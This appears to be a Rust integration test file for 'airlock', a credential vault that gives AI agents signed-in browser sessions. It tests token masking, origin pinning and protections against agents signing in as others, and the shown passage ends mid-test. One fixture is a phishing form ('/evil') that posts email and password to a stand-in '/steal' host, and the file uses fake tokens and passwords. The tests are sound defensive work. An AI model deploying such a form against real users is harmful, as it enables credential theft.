//! Signed-in sessions against a real browser.

mod support;

use std::path::PathBuf;
use std::sync::atomic::{AtomicUsize, Ordering::Relaxed};
use std::time::Duration;

use airlock_core::{Engine, EngineConfig, Finish};
use serde_json::json;
use support::run_few as run;
use support::*;

const TOKEN: &str = "ghs_16C7e42F292c6912E7710c838347Ae178B4a";

/// A site whose /login signs the visitor in with every kind of storage there is.
async fn shop() -> Site {
    site(|r| {
        let cookie = |name: &str| {
            r.headers
                .lines()
                .find_map(|l| l.strip_prefix("Cookie: "))
                .and_then(|c| c.split("; ").find_map(|c| c.strip_prefix(&format!("{name}="))))
                .map(str::to_string)
        };
        let (path, query) = r.path.split_once('?').unwrap_or((&r.path, ""));
        match path {
            "/login" => html(&format!(
                r#"<script>
                localStorage.auth = JSON.stringify({{ user: '{query}', token: '{TOKEN}' }});
                sessionStorage.tab = 'tab-{query}';
                const o = indexedDB.open('keys', 3);
                o.onupgradeneeded = () => {{
                    const s = o.result.createObjectStore('k', {{ keyPath: 'id' }});
                    s.createIndex('when', 'when');
                    o.result.createObjectStore('loose', {{ autoIncrement: true }});
                }};
                o.onsuccess = () => {{
                    const t = o.result.transaction(['k', 'loose'], 'readwrite');
                    t.objectStore('k').put({{ id: 'a', when: new Date(86400000), raw: new Uint8Array([1, 2, 250]), big: 7n, map: new Map([['x', new Set([1])]]), $: 'dollar' }});
                    t.objectStore('loose').put('loose-{query}');
                    t.oncomplete = () => document.body.append('signed in');
                }};</script>"#
            ))
            .header("Set-Cookie", &format!("sid={query}-{TOKEN}; HttpOnly; Path=/"))
            .header("Set-Cookie", "n=1; Path=/"),
            "/count" => {
                let n: u32 = cookie("n").and_then(|n| n.parse().ok()).unwrap_or(0);
                html(&format!("<p>count {n}</p>")).header("Set-Cookie", &format!("n={}; Path=/", n + 1))
            }
            "/out" => html("").status(302).header(
                "Location",
                &format!("http://other.localhost:{}/sso", r.host.split(':').nth(1).unwrap()),
            ),
            "/links" => html(&format!(
                r#"<a href="http://other.localhost:{0}/x?q=1">Leave</a> <a href="http://other.localhost:{0}/x" target=_blank>Popup</a>
                <a href="/out">Redirect</a> <a href="/who">Stay</a>
                <button onclick="window.open('http://other.localhost:{0}/x')">Script</button>
                <iframe src="http://other.localhost:{0}/embedded" width=300 height=60></iframe>"#,
                r.host.split(':').nth(1).unwrap()
            )),
            "/spoof" => html("").header("Set-Cookie", "airlock-marker=1; Path=/"),
            "/embedded" => html("<p>embedded widget</p>"),
            _ => html(&format!(
                r#"<p>cookie {}</p><p id=l></p><p id=s></p><p id=d></p><p id=e></p><script>
                l.textContent = 'local ' + (JSON.parse(localStorage.auth || '{{}}').user || 'none');
                e.textContent = 'echo ' + localStorage.auth;
                s.textContent = 'session ' + sessionStorage.tab;
                (async () => {{
                    if (!(await indexedDB.databases()).length) return d.textContent = 'idb none';
                    const o = indexedDB.open('keys');
                    o.onsuccess = () => {{
                        const t = o.result.transaction(['k', 'loose']);
                        const a = t.objectStore('k').index('when').getAll(), b = t.objectStore('loose').getAll();
                        t.oncomplete = () => {{ const r = a.result[0]; d.textContent = ['idb', o.result.version, r.when.getTime(), r.raw[2], typeof r.big, r.map.get('x').has(1), r.$, b.result[0]].join(' '); }};
                    }};
                }})();</script>"#,
                cookie("sid").unwrap_or("none".into())
            )),
        }
    })
    .await
}

/// Fails if a file in there has the token in the clear, and returns how many it read. Virus scanners look at every file when it
/// is first opened, which takes much longer than reading it. So several are opened at a time, and
/// only those of the browser that is asked about, not of all that other tests have open.
async fn no_token_in(dir: PathBuf) -> usize {
    let search = move || {
        let (mut dirs, mut files) = (vec![dir], Vec::new());
        while let Some(d) = dirs.pop() {
            for e in std::fs::read_dir(d).into_iter().flatten().flatten() {
                let dir = e.file_type().is_ok_and(|t| t.is_dir());
                if dir { &mut dirs } else { &mut files }.push(e.path());
            }
        }
        let token = aho_corasick::AhoCorasick::new([&TOKEN[..16]]).unwrap();
        let (next, read) = (AtomicUsize::new(0), AtomicUsize::new(0));
        std::thread::scope(|s| {
            for _ in 0..8 {
                s.spawn(|| {
                    while let Some(f) = files.get(next.fetch_add(1, Relaxed)) {
                        if let Ok(raw) = std::fs::read(f) {
                            read.fetch_add(1, Relaxed);
                            assert!(!token.is_match(&raw), "token in {f:?}");
                        }
                    }
                });
            }
        });
        read.into_inner()
    };
    tokio::task::spawn_blocking(search).await.unwrap()
}

#[test]
fn a_stored_login_comes_back_whole_and_stays_hidden() {
    run(async {
        let s = shop().await;
        let window = sign_in_window("ada", &s.url("app", "/login?ada"), &["app.localhost"]).await;
        assert!(no_token_in(window.profile_for_test().await.unwrap()).await > 5);
        window.shutdown().await;
        sign_in("bob", &s.url("app", "/login?bob"), &["app.localhost"]).await;
        let who = s.url("app", "/who");

        let mut a = Agent::open_with(json!({ "account": "ada", "url": who })).await;
        a.act(json!([{ "action": "wait", "text": "idb " }])).await;
        let t = a.page().await;
        for want in [
            "local ada",
            "session tab-ada",
            "idb 3 86400000 250 bigint true dollar loose-ada",
        ] {
            assert!(t.contains(want), "{want}: {t}");
        }
        // The page prints its own tokens; the agent must not see them.
        assert!(
            t.contains("cookie (hidden)") || t.contains("cookie ada-(hidden)"),
            "{t}"
        );
        assert!(t.contains("echo ") && !t.contains(&TOKEN[..12]), "{t}");

        // Another account and a session without one see nothing of it.
        let b = Agent::open_with(json!({ "account": "bob", "url": who })).await;
        assert!(
            b.last.contains("local bob") && !b.last.contains("ada"),
            "{}",
            b.last
        );
        let c = Agent::open(&who).await;
        assert!(
            c.last.contains("cookie none") && c.last.contains("local none"),
            "{}",
            c.last
        );

        // Neither the vault nor Chrome's scratch profile has it in the clear.
        a.act(json!([{ "action": "navigate", "url": who }])).await;
        assert!(no_token_in(test_vault().dir).await > 0);
        let engine = a.tools.engine();
        assert!(no_token_in(engine.profile_for_test().await.unwrap()).await > 5);
        for s in [a, b, c] {
            s.close().await;
        }
    });
}

#[test]
fn changes_made_while_working_are_kept() {
    run(async {
        let s = shop().await;
        sign_in("counter", &s.url("app", "/login?c"), &["app.localhost"]).await;
        let count = json!({ "account": "counter", "url": s.url("app", "/count") });
        let a = Agent::open_with(count.clone()).await;
        assert!(a.last.contains("count 1"), "{}", a.last);

        // One user at a time, here and in other processes.
        let busy = a.tools.call("open_session", count.clone()).await.unwrap();
        assert!(
            busy.as_text().contains("ACCOUNT_IN_USE"),
            "{}",
            busy.as_text()
        );
        assert!(busy.as_text().contains(&a.session), "{}", busy.as_text());
        let vault = a.tools.engine().vault().await.unwrap();
        assert!(vault.lease("counter").is_err());

        a.close().await;
        let a = Agent::open_with(count).await;
        assert!(a.last.contains("count 2"), "{}", a.last);
        // The deep state was not lost by a save that did not look at it.
        let mut a = a;
        a.act(json!([
            { "action": "navigate", "url": s.url("app", "/who") },
            { "action": "wait", "text": "loose-c" }
        ]))
        .await;
        a.close().await;
    });
}

#[test]
fn losing_the_cookie_jar_does_not_lose_the_login() {
    run(async {
        let s = shop().await;
        sign_in("crash", &s.url("app", "/login?z"), &["app.localhost"]).await;
        let engine = tools().await.engine().clone();
        let mut a =
            Agent::open_with(json!({ "account": "crash", "url": s.url("app", "/who") })).await;
        let session = engine.session(&a.session).await.unwrap();
        session.clear_cookies_for_test().await;
        let go = json!([{ "action": "navigate", "url": s.url("app", "/who") }]);
        assert!(a.act(go.clone()).await.contains("cookie none"));
        // A page cannot pass itself off as an intact jar.
        a.act(json!([{ "action": "navigate", "url": s.url("app", "/spoof") }]))
            .await;
        session.save_account(false).await.unwrap();
        assert!(!a.act(go).await.contains("cookie none"), "{}", a.last);
        // Closing every tab, as a user does with a window, must not lose it either.
        a.act(json!([{ "action": "close_tab" }])).await;
        assert!(session.is_empty());
        a.close().await;
        let mut a = Agent::open_with(json!({ "account": "crash" })).await;
        let t = a
            .act(json!([{ "action": "navigate", "url": s.url("app", "/who") }]))
            .await;
        assert!(!t.contains("cookie none") && t.contains("local z"), "{t}");
        a.close().await;
    });
}

#[test]
fn a_signed_in_session_stays_on_its_sites() {
    run(async {
        let s = shop().await;
        sign_in("pinned", &s.url("app", "/login?p"), &["app.localhost"]).await;
        let mut a =
            Agent::open_with(json!({ "account": "pinned", "url": s.url("app", "/links") })).await;
        assert!(a.last.contains("embedded widget"), "{}", a.last);
        for what in [
            "link \"Leave\"",
            "link \"Popup\"",
            "link \"Redirect\"",
            "button \"Script\"",
        ] {
            a.page().await;
            let t = a
                .act(json!([{ "action": "click", "ref": a.find(what) }]))
                .await;
            assert!(
                t.contains("tried to leave the sites of account"),
                "{what}: {t}"
            );
            let t = a.page().await;
            assert!(t.contains("Leave") && !t.contains("tabs: "), "{what}: {t}");
        }
        a.try_act(json!([{ "action": "navigate", "url": s.url("other", "/x") }]))
            .await;
        assert!(a.last.contains("ORIGIN_BLOCKED"), "{}", a.last);
        a.try_act(json!([{ "action": "navigate", "url": s.url("app", "/out") }]))
            .await;
        assert!(
            a.last.contains("airlock account login pinned"),
            "{}",
            a.last
        );
        assert_eq!(s.hits("/x").len() + s.hits("/sso").len(), 0);
        let t = a
            .act(json!([{ "action": "navigate", "url": s.url("app", "/who") }]))
            .await;
        assert!(t.contains("local p"), "{t}");
        a.close().await;
    });
}

#[test]
fn accounts_are_listed_and_errors_say_what_to_do() {
    run(async {
        let t = tools().await;
        let vault = t.engine().vault().await.unwrap();
        vault
            .add("fresh", "https://example.com/", vec!["example.com".into()])
            .unwrap();
        let list = t.call("list_accounts", json!({})).await.unwrap().as_text();
        assert!(
            list.contains("fresh: example.com (not signed in yet)"),
            "{list}"
        );
        for (name, code) in [
            ("fresh", "ACCOUNT_NOT_SIGNED_IN"),
            ("nobody", "ACCOUNT_NOT_FOUND"),
        ] {
            let r = t
                .call("open_session", json!({ "account": name }))
                .await
                .unwrap();
            assert!(r.is_error && r.as_text().contains(code), "{}", r.as_text());
        }
    });
}

#[test]
fn credentials_issued_a_moment_ago_are_hidden_everywhere() {
    run(async {
        const NEW: &str = "s:9b2f4c7e1a6d8035.QkFEQ0FGRTEyMzQ1Njc4OTA";
        let s = site(|r| match r.path.as_str() {
            "/login" => html("signed in").header("Set-Cookie", "a=1; Path=/"),
            _ => html(&format!(
                r#"<p>Your session <code id=c>{NEW}</code></p><p id=u></p><p id=l>untouched</p>
                <script>localStorage.access_token = '0f8fad5b-d9cb-469f-a165-70867728950e';
                u.textContent = 'id ' + localStorage.access_token;
                new MutationObserver(() => {{ l.textContent = 'covered'; }}).observe(c, {{ attributes: true }});</script>"#
            ))
            .header("Set-Cookie", &format!("sid={NEW}; HttpOnly; Path=/")),
        })
        .await;
        sign_in("rotate", &s.url("app", "/login"), &["app.localhost"]).await;
        let url = format!(
            "{}?next=0f8fad5b-d9cb-469f-a165-70867728950e",
            s.url("app", "/new")
        );
        let mut a = Agent::open_with(json!({ "account": "rotate", "url": url })).await;
        for part in ["9b2f4c7e", "QkFEQ0FG", "0f8fad5b"] {
            assert!(!a.last.contains(part), "{part}: {}", a.last);
        }
        assert!(a.last.contains("Your session") && a.last.contains("untouched"));
        let list = a
            .tools
            .call("list_sessions", json!({}))
            .await
            .unwrap()
            .as_text();
        assert!(!list.contains("0f8fad5b"), "{list}");
        let shot = a
            .tools
            .call(
                "observe",
                json!({ "session": a.session, "mode": "screenshot" }),
            )
            .await
            .unwrap();
        assert_eq!(shot.content[1]["mimeType"], "image/jpeg");
        let t = a.page().await;
        assert!(
            t.contains("covered"),
            "the shown token is masked in pictures: {t}"
        );
        a.close().await;
    });
}

/// Each origin shows and changes its own session storage; /login fills it.
async fn two_origins() -> Site {
    site(|r| {
        let port = r.host.split(':').nth(1).unwrap().to_string();
        match r.path.as_str() {
            "/login" => html(&format!(
                r#"<script>sessionStorage.t = 'kept'; localStorage.t = 'one';
                const big = indexedDB.open('aaa', 1), small = indexedDB.open('zzz', 1);
                big.onupgradeneeded = () => big.result.createObjectStore('s').put('x'.repeat(9e6), 1);
                small.onupgradeneeded = () => small.result.createObjectStore('s').put('tiny', 1);
                let n = 0; small.onsuccess = big.onsuccess = () => ++n == 2 && (location = 'http://a.app.localhost:{port}/second');
                </script>"#
            )),
            "/second" => html("<script>localStorage.t = 'two'</script>signed in"),
            "/clear" => html("<script>sessionStorage.clear()</script>cleared"),
            _ => html(
                r#"<p id=o></p><script>(async () => {
                const dbs = (await indexedDB.databases()).map(d => d.name).sort().join();
                const rows = name => new Promise(ok => { const q = indexedDB.open(name); q.onsuccess = () => { try { const g = q.result.transaction('s').objectStore('s').count(); g.onsuccess = () => ok(g.result); } catch { ok('none'); } }; });
                o.textContent = ['session', sessionStorage.t, 'local', localStorage.t, 'small', await rows('zzz')].join(' ');
                })()</script>"#,
            ),
        }
    })
    .await
}

#[test]
fn every_origin_of_an_account_is_kept() {
    run(async {
        let s = two_origins().await;
        sign_in("multi", &s.url("app", "/login"), &["app.localhost"]).await;
        // The interactive browser had moved on to the second origin, so its tab could
        // not be asked for the first one's session storage. An agent's tab can.
        let first = json!({ "account": "multi", "url": s.url("app", "/show") });
        let mut a = Agent::open_with(first.clone()).await;
        a.act(json!([{ "action": "wait", "text": "small 1" }]))
            .await;
        let t = a.page().await;
        assert!(t.contains("local one"), "{t}");
        // The blank pages are not history.
        a.try_act(json!([{ "action": "back" }])).await;
        assert!(a.last.contains("no page to go back to"), "{}", a.last);
        a.act(json!([{ "action": "navigate", "url": s.url("app", "/login") }]))
            .await;
        a.act(json!([{ "action": "wait", "text": "signed in" }]))
            .await;
        a.close().await;

        let mut a = Agent::open_with(first.clone()).await;
        a.act(json!([{ "action": "wait", "text": "session kept local one small 1" }]))
            .await;
        let t = a
            .act(json!([{ "action": "navigate", "url": s.url("a.app", "/show") }]))
            .await;
        assert!(t.contains("local two"), "{t}");
        a.act(json!([{ "action": "navigate", "url": s.url("app", "/clear") }]))
            .await;
        a.close().await;

        // What the site cleared stays cleared.
        let mut a = Agent::open_with(first).await;
        a.act(json!([{ "action": "wait", "text": "session local one small 1" }]))
            .await;
        a.close().await;
    });
}

#[test]
fn giving_up_on_opening_frees_the_account() {
    run(async {
        let s = shop().await;
        sign_in("hasty", &s.url("app", "/login?h"), &["app.localhost"]).await;
        let t = tools().await;
        for ms in [0, 5, 20, 60, 120] {
            let (t2, url) = (t.clone(), s.url("app", "/who"));
            let call = tokio::spawn(async move {
                t2.call("open_session", json!({ "account": "hasty", "url": url }))
                    .await
            });
            tokio::time::sleep(std::time::Duration::from_millis(ms)).await;
            call.abort();
            // It may have been turned away before we cancelled it.
            if let Ok(Some(done)) = call.await {
                assert!(
                    done.as_text().contains("already open"),
                    "{}",
                    done.as_text()
                );
            }
        }
        // Cancelled before it was handed over: closed by itself. Cancelled later, the
        // session is listed and can be closed.
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
        loop {
            for open in t.engine().sessions().await {
                if open.summary().contains("account=hasty") {
                    t.engine().close_session(&open.id).await.unwrap();
                }
            }
            let r = t
                .call("open_session", json!({ "account": "hasty" }))
                .await
                .unwrap();
            if !r.is_error {
                break;
            }
            assert!(std::time::Instant::now() < deadline, "{}", r.as_text());
            tokio::time::sleep(std::time::Duration::from_millis(100)).await;
        }
    });
}

#[test]
fn credentials_cannot_be_pieced_together() {
    run(async {
        let s = site(|r| match r.path.split('?').next().unwrap() {
            "/login" => html("signed in").header("Set-Cookie", &format!("sid={TOKEN}; HttpOnly; Path=/")),
            "/api" => typed("application/json", format!(r#"{{"note":"{TOKEN}","n":1}}"#)),
            _ => html(&format!(
                r#"<p>Key {TOKEN} here</p><a href="/x">See {TOKEN}</a>
                <script>fetch('/api?q={TOKEN}').then(r => r.json()).then(() => document.body.append('loaded'))</script>"#
            )),
        })
        .await;
        sign_in("pieces", &s.url("app", "/login"), &["app.localhost"]).await;
        let mut a =
            Agent::open_with(json!({ "account": "pieces", "url": s.url("app", "/p") })).await;
        a.act(json!([{ "action": "wait", "text": "LOADED" }])).await;
        a.page().await;
        let link = a.find("link \"See");
        // Searching must not tell whether a guess is right.
        for guess in ["ghs_16", "c7E42f", "78B4a", "Key ghs_16C7e4"] {
            let t = a.observe(json!({ "find": guess })).await;
            assert!(t.contains("no line matches"), "{guess}: {t}");
            for gone in [false, true] {
                let step = json!([{ "action": "wait", "text": guess, "gone": gone, "ms": 200 }]);
                assert_eq!(a.try_act(step).await.is_error, !gone, "{guess}: {}", a.last);
            }
            let t = a.observe(json!({ "mode": "network", "find": guess })).await;
            assert!(t.contains("no matching"), "{guess}: {t}");
        }
        for guess in [
            "See ghs_16C7e42F292c6912E77…",
            "See ghs_16C7e42F292c6912E78…",
        ] {
            a.try_act(json!([{ "action": "click", "name": guess }]))
                .await;
            assert!(a.last.contains("ELEMENT_NOT_FOUND"), "{guess}: {}", a.last);
        }
        a.act(json!([{ "action": "wait", "text": "HERE" }])).await;
        // Nor may a cut through the middle give away a part.
        let list = a.observe(json!({ "mode": "network" })).await;
        let id: u32 = list
            .split("\nid=")
            .nth(1)
            .unwrap()
            .split(' ')
            .next()
            .unwrap()
            .parse()
            .unwrap();
        for offset in 0..40 {
            let t = a
                .observe(json!({ "mode": "network", "id": id, "offset": offset }))
                .await;
            for w in TOKEN.as_bytes().windows(6) {
                assert!(
                    !t.contains(std::str::from_utf8(w).unwrap()),
                    "{offset}: {t}"
                );
            }
        }
        let t = a.observe(json!({ "ref": link })).await;
        assert!(t.contains("See (hidden)"), "{t}");
        a.close().await;
    });
}

#[test]
fn an_agent_cannot_sign_in_as_somebody_else() {
    run(async {
        let s = pages(&[
            ("/login", "<script>localStorage.a = 1</script>signed in"),
            (
                "/form",
                r#"<form><label>User <input id=u></label><label>Password <input id=p type=password></label></form>
                <p id=o></p><script>p.oninput = () => o.textContent = 'typed ' + p.value.length</script>"#,
            ),
        ])
        .await;
        sign_in("victim", &s.url("app", "/login"), &["app.localhost"]).await;
        let mut a =
            Agent::open_with(json!({ "account": "victim", "url": s.url("app", "/form") })).await;
        let (user, pass) = (a.find("\"User\""), a.find("\"Password\""));
        a.act(json!([{ "action": "type", "ref": user, "text": "mallory" }]))
            .await;
        a.try_act(json!([{ "action": "type", "ref": pass, "text": "hunter2" }]))
            .await;
        assert!(
            a.last.contains("USER_ONLY") && a.last.contains("sign_in"),
            "{}",
            a.last
        );
        a.act(json!([{ "action": "click", "ref": pass }])).await;
        a.try_act(json!([{ "action": "press", "key": "h" }])).await;
        assert!(a.last.contains("USER_ONLY"), "{}", a.last);
        assert!(!a.page().await.contains("typed"));
        a.close().await;
    });
}

#[test]
fn an_account_outlives_its_browser_and_a_damaged_file() {
    run(async {
        let s = shop().await;
        let login = s.url("app", "/login?d");
        sign_in("sturdy", &login, &["app.localhost"]).await;
        let engine = airlock_core::Engine::new(test_config());
        let open = || airlock_core::OpenOptions {
            account: Some("sturdy".into()),
            ..Default::default()
        };
        engine.open_session(open()).await.unwrap();
        engine.kill_browser_for_test().await;
        let again = engine.open_session(open()).await.unwrap();
        engine.close_session(&again.id).await.unwrap();

        let vault = engine.vault().await.unwrap();
        let file = test_vault()
            .dir
            .join("accounts")
            .join(vault.account("sturdy").unwrap().id);
        std::fs::write(&file, "junk").unwrap();
        let e = engine.open_session(open()).await.err().unwrap();
        assert_eq!(e.code, airlock_core::Code::VaultUnavailable, "{e}");
        std::fs::remove_file(&file).unwrap();
        let e = engine.open_session(open()).await.err().unwrap();
        assert_eq!(e.code, airlock_core::Code::AccountNotSignedIn, "{e}");
        std::fs::write(&file, "junk").unwrap();
        // Signing in again mends it.
        sign_in("sturdy", &login, &["app.localhost"]).await;
        let ok = engine.open_session(open()).await.unwrap();
        engine.close_session(&ok.id).await.unwrap();
        engine.shutdown().await;
    });
}

#[test]
fn a_login_shared_with_the_parent_domain_is_kept() {
    run(async {
        let s = site(|r| match r.path.as_str() {
            "/login" => {
                html("signed in").header("Set-Cookie", "wide=1; Domain=app.localhost; Path=/")
            }
            _ => html(if r.headers.contains("wide=1") {
                "has it"
            } else {
                "lost it"
            }),
        })
        .await;
        sign_in("narrow", &s.url("a.app", "/login"), &["a.app.localhost"]).await;
        let a = Agent::open_with(json!({ "account": "narrow", "url": s.url("a.app", "/") })).await;
        assert!(a.last.contains("has it"), "{}", a.last);
        a.close().await;
    });
}

#[test]
fn a_locked_vault_opens_only_with_its_passphrase() {
    run(async {
        let s = shop().await;
        let mut cfg = test_config();
        // Not the shared one: the other tests would find it locked.
        cfg.vault.dir = tempfile::tempdir().unwrap().keep();
        let engine = airlock_core::Engine::new(cfg.clone());
        let pass = |p: &str| p.to_string().into();
        let vault = engine.vault().await.unwrap();
        vault
            .add("a", &s.url("app", "/"), vec!["app.localhost".into()])
            .unwrap();
        vault
            .lease("a")
            .unwrap()
            .store(br#"{"cookies":[]}"#)
            .unwrap();
        drop(vault);
        engine
            .set_passphrase(None, Some(pass("correct horse")))
            .await
            .unwrap();
        let open = || airlock_core::OpenOptions {
            account: Some("a".into()),
            ..Default::default()
        };
        let s1 = engine.open_session(open()).await.unwrap();
        engine.lock_vault().await.unwrap();
        assert!(engine.session(&s1.id).await.is_err());
        assert!(engine.vault_locked().await.unwrap());
        let e = engine.open_session(open()).await.err().unwrap();
        assert_eq!(e.code, airlock_core::Code::VaultLocked, "{e}");
        let e = engine.accounts().await.err().unwrap();
        assert_eq!(e.code, airlock_core::Code::VaultLocked, "{e}");
        let e = engine
            .unlock_vault(pass("wrong horse"))
            .await
            .err()
            .unwrap();
        assert_eq!(e.code, airlock_core::Code::BadRequest, "{e}");
        engine.unlock_vault(pass("correct horse")).await.unwrap();
        engine.open_session(open()).await.unwrap();
        engine.shutdown().await;
        std::fs::remove_dir_all(cfg.vault.dir).unwrap();
    });
}

#[test]
fn a_cancelled_sign_in_changes_nothing() {
    run(async {
        let s = shop().await;
        sign_in("keeper", &s.url("app", "/login?ada"), &["app.localhost"]).await;
        let engine = Engine::new(EngineConfig {
            interactive: true,
            warm_sessions: 0,
            ..test_config()
        });
        let who = json!({ "account": "keeper", "url": s.url("app", "/who") });
        for (finish, name) in [(Finish::Cancel, "local ada"), (Finish::Save, "local bob")] {
            // Long enough for the state to be collected along the way.
            let done = async {
                tokio::time::sleep(Duration::from_millis(4500)).await;
                finish
            };
            let r = engine
                .sign_in("keeper", Some(&s.url("app", "/login?bob")), done)
                .await;
            assert_eq!(r.is_ok(), finish == Finish::Save, "{r:?}");
            let a = Agent::open_with(who.clone()).await;
            assert!(a.last.contains(name), "{finish:?}: {}", a.last);
            a.close().await;
        }
        engine.shutdown().await;
    });
}

#[test]
fn copies_of_an_account_can_look_but_not_touch() {
    run(async {
        let s = site(|r| match r.path.split('?').next().unwrap() {
            "/login" => html("<script>localStorage.who = 'ada'; document.cookie = 'k=1; path=/'</script>signed in"),
            "/set" => html("<script>localStorage.who = 'changed'; document.cookie = 'k=2; path=/'</script>set"),
            "/" => html(
                r#"<p id=o></p><script>o.textContent = localStorage.who + ' ' + document.cookie;
                const go = (m, u) => fetch(u, { method: m }).then(() => o.textContent += ' done', () => o.textContent += ' refused');
                </script><button onclick="go('POST', '/api/save')">Save</button><button onclick="go('POST', '/api/search')">Search</button>"#,
            ),
            _ => typed("text/plain", "x"),
        })
        .await;
        sign_in("forked", &s.url("app", "/login"), &["app.localhost"]).await;
        let home = s.url("app", "/");
        let copy = json!({ "account": "forked", "url": home, "read_only": true });

        // Copies need nobody's leave, and neither does the account next to them.
        let mut early = Agent::open_with(copy.clone()).await;
        assert!(early.last.contains("ada k=1"), "{}", early.last);
        let mut a =
            Agent::open_with(json!({ "account": "forked", "url": s.url("app", "/set") })).await;
        // A copy shows the account as it is now, not as it was saved.
        let (mut b, c) = tokio::join!(
            Agent::open_with(copy.clone()),
            Agent::open_with(copy.clone())
        );
        for x in [&b, &c] {
            assert!(x.last.contains("changed k=2"), "{}", x.last);
        }
        let steps = json!([{ "action": "click", "ref": b.find("\"Save\"") }, { "action": "wait", "text": "refused" }]);
        b.act(steps).await;
        assert!(b.last.contains("read-only"), "{}", b.last);
        assert_eq!(s.hits("/api/save").len(), 0);
        b.page().await;
        let steps = json!([{ "action": "click", "ref": b.find("\"Search\"") }, { "action": "wait", "text": "done" }]);
        b.act(steps).await;

        // What happens in a copy stays there.
        early
            .act(json!([{ "action": "navigate", "url": s.url("app", "/set") }]))
            .await;
        early.close().await;
        a.act(json!([{ "action": "navigate", "url": home }])).await;
        assert!(a.last.contains("changed k=2"));
        for x in [a, b, c] {
            x.close().await;
        }
        let r = tools()
            .await
            .call("open_session", json!({ "read_only": true }))
            .await
            .unwrap();
        assert!(r.is_error, "a copy of nothing");
    });
}

/// A site that signs people in with a name, a password and a code, in as many steps.
async fn guarded_site() -> Site {
    site(|r| {
        let signed_in = r.headers.contains("sid=good");
        let ok = |p: &str| p.to_string();
        match (&*r.method, r.path.split('?').next().unwrap()) {
            (_, "/home") if signed_in => html("Welcome back <a href=/out>x</a>"),
            (_, "/deep") if signed_in => html("Deep page"),
            ("GET", "/home" | "/deep") => html("").status(302).header("Location", "/login"),
            (_, "/out") => html("bye").header("Set-Cookie", "sid=; Max-Age=0; Path=/"),
            (_, "/begin") => html("<script>localStorage.x = 1; document.cookie = 'sid=old; path=/'</script>signed in"),
            ("GET", "/login") => html(&ok(
                "<title>Sign in</title><form method=post action=/login><input name=email type=email><button>Next</button></form>",
            )),
            ("POST", "/login") if r.body.contains("pass") && !r.body.contains("pass=s3cret%26word") => html(
                "<title>Sign in</title>Wrong password<form method=post action=/login><input type=password name=pass><button>Sign in</button></form>",
            ),
            ("POST", "/login") if r.body.contains("pass") => html(
                "<form id=f method=post action=/code><input name=otp maxlength=6 inputmode=numeric autocomplete=one-time-code><button>Verify</button></form>",
            ),
            ("GET", "/ar") => html(
                "<script>document.title = 'تسجيل الدخول'</script><form id=f method=post action=/ar><input name=u placeholder='البريد أو اسم المستخدم'><button type=button onclick='f.submit()'>التالي</button></form>",
            ),
            ("POST", "/login" | "/ar") => html(&format!(
                "<title>Sign in</title><p>{}</p><form method=post action=/login><input type=password name=pass><button>Sign in</button></form>",
                r.body
            )),
            ("POST", "/code") => html("").status(302).header("Location", "/home").header("Set-Cookie", "sid=good; Path=/; HttpOnly"),
            (_, "/evil") => html(
                "<title>Sign in</title><form method=post action=\"http://other.localhost/steal\"><input name=email type=email><input type=password name=pass><button>Go</button></form>",
            ),
            (_, "/sudo") => html("<form method=post action=/login><input type=password name=pass><button>Confirm</button></form>"),
            (_, "/echo") => html("your password is s3cret&amp;word"),
            _ => html("?"),
        }
    })
    .await
}

#[test]
fn expired_logins_are_renewed_without_the_agent_seeing_them() {
    use airlock_core::vault::Login;
    run(async {
        let s = guarded_site().await;
        sign_in("again", &s.url("app", "/begin"), &["app.localhost"]).await;
        let engine = tools().await.engine().clone();
        let login = |password: &str, url: &str| Login {
            url: s.url("app", url),
            user: "ada@example.com".into(),
            password: password.into(),
            totp: Some("GEZD GNBV GY3T QOJQ GEZD GNBV GY3T QOJQ".into()),
        };
        // Nowhere else than on the account's own sites, and not in the open.
        for bad in ["http://example.com/login", "https://example.com/login"] {
            let mut l = login("x", "/");
            l.url = bad.into();
            assert!(engine.set_login("again", Some(l)).await.is_err(), "{bad}");
        }
        let open = |path: &str| json!({ "account": "again", "url": s.url("app", path) });

        // Without a stored login the agent is told whom to ask.
        let mut a = Agent::open_with(open("/deep")).await;
        a.try_act(json!([{ "action": "sign_in" }])).await;
        assert!(
            a.last.contains("USER_ONLY") && a.last.contains("ask_user"),
            "{}",
            a.last
        );

        // A wrong one is tried once and never again.
        engine
            .set_login("again", Some(login("wrong", "/login")))
            .await
            .unwrap();
        a.try_act(json!([{ "action": "sign_in" }])).await;
        assert!(a.last.contains("did not accept"), "{}", a.last);
        let tries = |s: &Site| {
            s.hits("/login")
                .iter()
                .filter(|h| h.body.contains("pass"))
                .count()
        };
        assert_eq!(tries(&s), 1);
        a.try_act(json!([{ "action": "sign_in" }])).await;
        assert!(a.last.contains("not tried again"), "{}", a.last);
        assert_eq!(tries(&s), 1);

        // The right one works on the way to a page, and what the agent sees of it is
        // the page.
        engine
            .set_login("again", Some(login("s3cret&word", "/login")))
            .await
            .unwrap();
        a.act(json!([{ "action": "navigate", "url": s.url("app", "/deep") }]))
            .await;
        assert!(
            a.last.contains("Deep page") && a.last.contains("signed in again"),
            "{}",
            a.last
        );
        let code = s.hits("/code")[0].body.clone();
        assert!(code.starts_with("otp=") && code.len() == 10, "{code}");
        a.act(json!([{ "action": "navigate", "url": s.url("app", "/echo") }]))
            .await;
        assert!(
            a.last.contains("(hidden)") && !a.last.contains("s3cret"),
            "{}",
            a.last
        );

        // It was saved, so the next session starts signed in.
        a.close().await;
        let mut a = Agent::open_with(open("/deep")).await;
        assert!(
            a.last.contains("Deep page") && !a.last.contains("again"),
            "{}",
            a.last
        );

        // The fields are found in Arabic too.
        engine
            .set_login("again", Some(login("s3cret&word", "/ar")))
            .await
            .unwrap();
        a.act(json!([{ "action": "navigate", "url": s.url("app", "/out") }]))
            .await;
        a.act(json!([{ "action": "sign_in" }])).await;
        assert!(s.hits("/ar").iter().any(|h| h.body.contains("u=ada")));
        a.act(json!([{ "action": "navigate", "url": s.url("app", "/deep") }]))
            .await;
        assert!(a.last.contains("Deep page"), "{}", a.last);

        // A page that would send it elsewhere gets nothing, nor does one that only
        // wants the password: that is for the user to decide, who is not there.
        for (path, why) in [("/evil", "another site"), ("/sudo", "APPROVAL_UNAVAILABLE")] {
            engine
                .set_login("again", Some(login("s3cret&word", path)))
                .await
                .unwrap();
            a.act(json!([{ "action": "navigate", "url": s.url("app", "/echo") }]))
                .await;
            a.try_act(json!([{ "action": "sign_in" }])).await;
            assert!(a.last.contains(why), "{path}: {}", a.last);
        }
        assert!(s.hits("/steal").is_empty());
        a.close().await;

        // The history knows about it, but not with what.
        let mut told = String::new();
